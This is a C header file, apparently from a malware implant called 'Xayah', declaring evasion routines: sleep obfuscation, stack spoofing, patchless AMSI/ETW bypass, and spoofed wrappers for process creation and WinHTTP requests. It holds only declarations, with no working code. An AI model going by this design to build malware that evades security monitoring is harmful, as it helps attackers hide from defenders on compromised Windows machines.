/*
 * Evasion.h: Sleep obfuscation, stack spoofing, patchless AMSI/ETW
 */
#ifndef XAYAH_EVASION_H
#define XAYAH_EVASION_H

#include <windows.h>
#include <winhttp.h>

BOOL EvasionInit( VOID );
VOID XayahSleep( DWORD Milliseconds );

/* Spoofed wrappers for noisy APIs */
BOOL SpoofCreateProcessA(
    LPCSTR lpApplicationName, LPSTR lpCommandLine,
    LPSECURITY_ATTRIBUTES lpProcessAttributes,
    LPSECURITY_ATTRIBUTES lpThreadAttributes,
    BOOL bInheritHandles, DWORD dwCreationFlags,
    LPVOID lpEnvironment, LPCSTR lpCurrentDirectory,
    LPSTARTUPINFOA lpStartupInfo, LPPROCESS_INFORMATION lpProcessInformation
);

BOOL SpoofWinHttpSendRequest(
    HINTERNET hRequest, LPCWSTR lpszHeaders, DWORD dwHeadersLength,
    LPVOID lpOptional, DWORD dwOptionalLength,
    DWORD dwTotalLength, DWORD_PTR dwContext
);

#endif /* XAYAH_EVASION_H */
